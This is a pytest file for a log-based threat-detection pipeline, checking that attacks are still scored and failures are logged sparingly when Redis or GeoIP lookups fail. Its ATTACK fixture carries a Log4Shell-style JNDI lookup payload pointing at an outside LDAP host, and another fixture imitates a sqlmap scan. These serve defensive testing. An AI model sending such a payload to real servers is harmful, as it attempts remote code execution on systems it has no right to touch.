"""
©AngelaMos | 2026
test_degradation.py

Tests that a part of the system that fails costs its own
contribution to the score, and not the request

An attack has to be scored while Redis refuses connections,
while Redis accepts them and never answers, and while GeoIP
lookups fail. Without Redis a request gets the features of a
client's first request, which are values the models know, and
the history of a client counts again after the outage.
Every command costs a timeout while Redis does not answer, so
the pipeline and the dispatcher stop asking it together.
Lines in another log format are counted and reported. A
failure that hits every request is not logged for each of
them, because the log would otherwise hold nothing else

Failing models are covered by test_batching

Connects to:
  core/ingestion/pipeline - Pipeline
  core/redis_manager      - RedisManager, RedisBreaker
  core/enrichment/geoip   - GeoIPService
  core/alerts/dispatcher  - AlertDispatcher
  tests/mmdb              - a database for GeoIPService
"""

import asyncio
import logging
from collections.abc import AsyncIterator
from pathlib import Path
from types import SimpleNamespace

import fakeredis
import fakeredis.aioredis
import pytest
import redis.asyncio as aioredis
from redis.exceptions import RedisError
from sqlalchemy import select
from sqlalchemy.ext.asyncio import AsyncEngine, AsyncSession, async_sessionmaker

from app.core import redis_manager as redis_manager_module
from app.core.alerts.dispatcher import AlertDispatcher
from app.core.detection.ensemble import classify_severity
from app.core.detection.rules import RuleEngine
from app.core.enrichment.geoip import GeoIPService
from app.core.ingestion.pipeline import Pipeline, ScoredRequest
from app.core.redis_manager import REDIS_RETRY_SECONDS, RedisBreaker, RedisManager
from app.models.threat_event import ThreatEvent
from tests.mmdb import city_database


REFUSED_REDIS_URL = "redis://127.0.0.1:1"
CONNECTIONS_AT_STARTUP = 1
TIMEOUT_SECONDS = 30


def _line(uri: str = "/", ip: str = "203.0.113.66", status: int = 200) -> str:
    """
    Log line of one request
    """
    return (
        f'{ip} - - [22/Dec/2026:15:00:00 +0000] "GET {uri} HTTP/1.1" '
        f'{status} 512 "-" "curl/8.11.1"'
    )


ATTACK = _line("/?x=${jndi:ldap://198.51.100.66/a}")
SCAN = _line().replace("curl/8.11.1", "sqlmap/1.8")


async def _run(
    lines: list[str],
    redis: aioredis.Redis,
    geoip: GeoIPService | None = None,
) -> tuple[list[ScoredRequest],
           dict[str,
                int]]:
    """
    Results and counters of a pipeline that was given these lines
    """
    results: list[ScoredRequest] = []

    async def collect(scored: ScoredRequest) -> None:
        results.append(scored)

    pipeline = Pipeline(redis, RuleEngine(), geoip, on_result = collect)
    await pipeline.start()
    async with asyncio.timeout(TIMEOUT_SECONDS):
        for line in lines:
            await pipeline.raw_queue.put(line)
        await pipeline.stop()
    return results, pipeline.stats


def _severities(results: list[ScoredRequest]) -> list[str]:
    """
    Severity of each result
    """
    return [classify_severity(scored.final_score) for scored in results]


def _reports(caplog: pytest.LogCaptureFixture) -> list[str]:
    """
    Every warning and error logged so far
    """
    return [
        record.getMessage()
        for record in caplog.records
        if record.levelno >= logging.WARNING
    ]


@pytest.fixture
async def redis() -> AsyncIterator[aioredis.Redis]:
    """
    A Redis that works
    """
    client = fakeredis.aioredis.FakeRedis(decode_responses = True)
    yield client
    await client.aclose()


@pytest.fixture
async def refusing_redis() -> AsyncIterator[aioredis.Redis]:
    """
    A client whose Redis is not running
    """
    client = aioredis.from_url(REFUSED_REDIS_URL, decode_responses = True)
    yield client
    await client.aclose()


async def test_attack_is_scored_while_redis_is_down(
    refusing_redis: aioredis.Redis,
) -> None:
    """
    The payload rules do not need the history of the client
    """
    results, stats = await _run([ATTACK], refusing_redis)

    assert _severities(results) == ["HIGH"]
    assert stats["window_errors"] == 1
    assert stats["enrich_errors"] == 0


@pytest.mark.parametrize("status", [200, 404])
async def test_request_without_history_looks_like_a_first_one(
    status: int,
    redis: aioredis.Redis,
    refusing_redis: aioredis.Redis,
) -> None:
    """
    A request scored without Redis has the features of a new client
    """
    line = _line("/docs/setup", status = status)
    [first], _ = await _run([line], redis)
    [alone], _ = await _run([line], refusing_redis)

    assert alone.feature_vector == first.feature_vector


async def test_history_counts_again_after_an_outage(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    Requests sent during an outage are missing from the window, and later ones
    are not
    """
    monkeypatch.setattr(redis_manager_module, "REDIS_RETRY_SECONDS", 0)
    server = fakeredis.FakeServer()
    redis = fakeredis.aioredis.FakeRedis(server = server, decode_responses = True)
    results: asyncio.Queue[ScoredRequest] = asyncio.Queue()
    pipeline = Pipeline(redis, RuleEngine(), on_result = results.put)
    await pipeline.start()

    counts = []
    async with asyncio.timeout(TIMEOUT_SECONDS):
        for server.connected in (True, False, False, True):
            await pipeline.raw_queue.put(_line())
            counts.append((await results.get()).features["req_count_1m"])
        await pipeline.stop()

    assert counts == [1, 1, 1, 2]


def test_redis_is_left_alone_for_a_while(monkeypatch: pytest.MonkeyPatch) -> None:
    """
    After a failure, the next command that is sent is the first one after the
    pause. Those before it fail at once, for the same reason
    """
    clock = SimpleNamespace(now = 1000.0)
    monkeypatch.setattr(
        redis_manager_module,
        "time",
        SimpleNamespace(monotonic = lambda: clock.now)
    )
    breaker = RedisBreaker()
    sent = []

    def send() -> None:
        """
        Note when a command is sent, and fail as if nobody answered
        """
        with breaker.guard():
            sent.append(clock.now)
            raise RedisError("no answer")

    for clock.now in (1000.0, 1000.0, 999.9 + REDIS_RETRY_SECONDS, 2000.0):
        with pytest.raises(RedisError, match = "no answer"):
            send()

    assert sent == [1000.0, 2000.0]


@pytest.mark.parametrize(
    ("line",
     "stored",
     "unpublished"),
    [
        (ATTACK,
         50,
         50),
        (SCAN,
         50,
         50),
        (_line(),
         0,
         0),
    ],
)
async def test_redis_that_never_answers_does_not_stop_detection(
    line: str,
    stored: int,
    unpublished: int,
    mute_redis: list[object],
    db_engine: AsyncEngine,
) -> None:
    """
    One request finds out, and no part of the ones behind it waits as well: not
    the history, nor the search for repeated alerts, the alert, or the sample
    """
    sessions = async_sessionmaker(db_engine, class_ = AsyncSession)
    manager = RedisManager()
    await manager.connect()
    assert manager.client is not None
    breaker = RedisBreaker()
    dispatcher = AlertDispatcher(manager.client, sessions, breaker)
    pipeline = Pipeline(
        manager.client,
        RuleEngine(),
        on_result = dispatcher.dispatch,
        redis_breaker = breaker,
    )
    await pipeline.start()
    async with asyncio.timeout(TIMEOUT_SECONDS):
        for _ in range(50):
            await pipeline.raw_queue.put(line)
        await pipeline.stop()
        await dispatcher.stop()
    await manager.disconnect()

    async with sessions() as session:
        events = (await session.execute(select(ThreatEvent))).all()
    assert len(events) == stored
    assert pipeline.stats["window_errors"] == 50
    assert pipeline.stats["dispatch_errors"] == unpublished
    assert len(mute_redis) == CONNECTIONS_AT_STARTUP + 1


async def test_attack_is_scored_while_geoip_fails(redis: aioredis.Redis) -> None:
    """
    A lookup that raises costs the location
    """
    Path("GeoLite2-City.mmdb").write_bytes(city_database())
    geoip = GeoIPService("GeoLite2-City.mmdb", "downloads")
    await geoip.start()
    reader = geoip._maxmind.city.reader
    assert reader is not None
    reader.close()

    results, stats = await _run([_line(ATTACK.split()[6], "8.8.8.8")], redis, geoip)
    await geoip.stop()

    assert _severities(results) == ["HIGH"]
    assert results[0].geo is None
    assert stats["geoip_errors"] == 1
    assert stats["enrich_errors"] == 0


async def test_lines_in_another_format_are_counted_and_reported(
    redis: aioredis.Redis,
    caplog: pytest.LogCaptureFixture,
) -> None:
    """
    An nginx with its own log_format shows up in the log as an error. The line
    itself may hold credentials and stays out of it
    """
    line = (
        '{"remote_addr": "203.0.113.9", "status": 200, '
        '"request": "GET /?token=hunter2 HTTP/1.1"}'
    )
    results, stats = await _run([line] * 10, redis)

    assert results == []
    assert stats["parsed"] == 0
    assert stats["parse_errors"] == 10
    assert len(_reports(caplog)) == 1
    assert "combined" in _reports(caplog)[0]
    assert "hunter2" not in caplog.text


async def test_lasting_failure_is_logged_once(
    refusing_redis: aioredis.Redis,
    caplog: pytest.LogCaptureFixture,
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """
    An outage does not push everything else out of the log
    """
    monkeypatch.setattr(redis_manager_module, "REDIS_RETRY_SECONDS", 0)
    _, stats = await _run([ATTACK] * 20, refusing_redis)

    assert stats["window_errors"] == 20
    assert len(_reports(caplog)) == 1
    assert "127.0.0.1:1" in _reports(caplog)[0]
    assert "(1 so far)" in _reports(caplog)[0]


async def test_scan_is_stored_without_redis(
    refusing_redis: aioredis.Redis,
    db_engine: AsyncEngine,
    caplog: pytest.LogCaptureFixture,
) -> None:
    """
    Without Redis nobody knows which alerts are repeats, so all of them are
    stored. The log says why, once
    """
    sessions = async_sessionmaker(db_engine, class_ = AsyncSession)
    dispatcher = AlertDispatcher(refusing_redis, sessions)
    pipeline = Pipeline(refusing_redis, RuleEngine(), on_result = dispatcher.dispatch)
    await pipeline.start()
    for _ in range(20):
        await pipeline.raw_queue.put(SCAN)
    await pipeline.stop()
    await dispatcher.stop()

    async with sessions() as session:
        assert len((await session.execute(select(ThreatEvent))).all()) == 20
    reports = [report for report in _reports(caplog) if "repeated alerts" in report]
    assert len(reports) == 1


async def test_ordinary_request_is_dispatched_without_redis(
    refusing_redis: aioredis.Redis,
) -> None:
    """
    Losing a training sample is not a failed dispatch
    """
    dispatcher = AlertDispatcher(
        refusing_redis,
        async_sessionmaker(class_ = AsyncSession)
    )
    pipeline = Pipeline(refusing_redis, RuleEngine(), on_result = dispatcher.dispatch)
    await pipeline.start()
    await pipeline.raw_queue.put(_line())
    await pipeline.stop()

    assert pipeline.stats["dispatched"] == 1
    assert pipeline.stats["dispatch_errors"] == 0
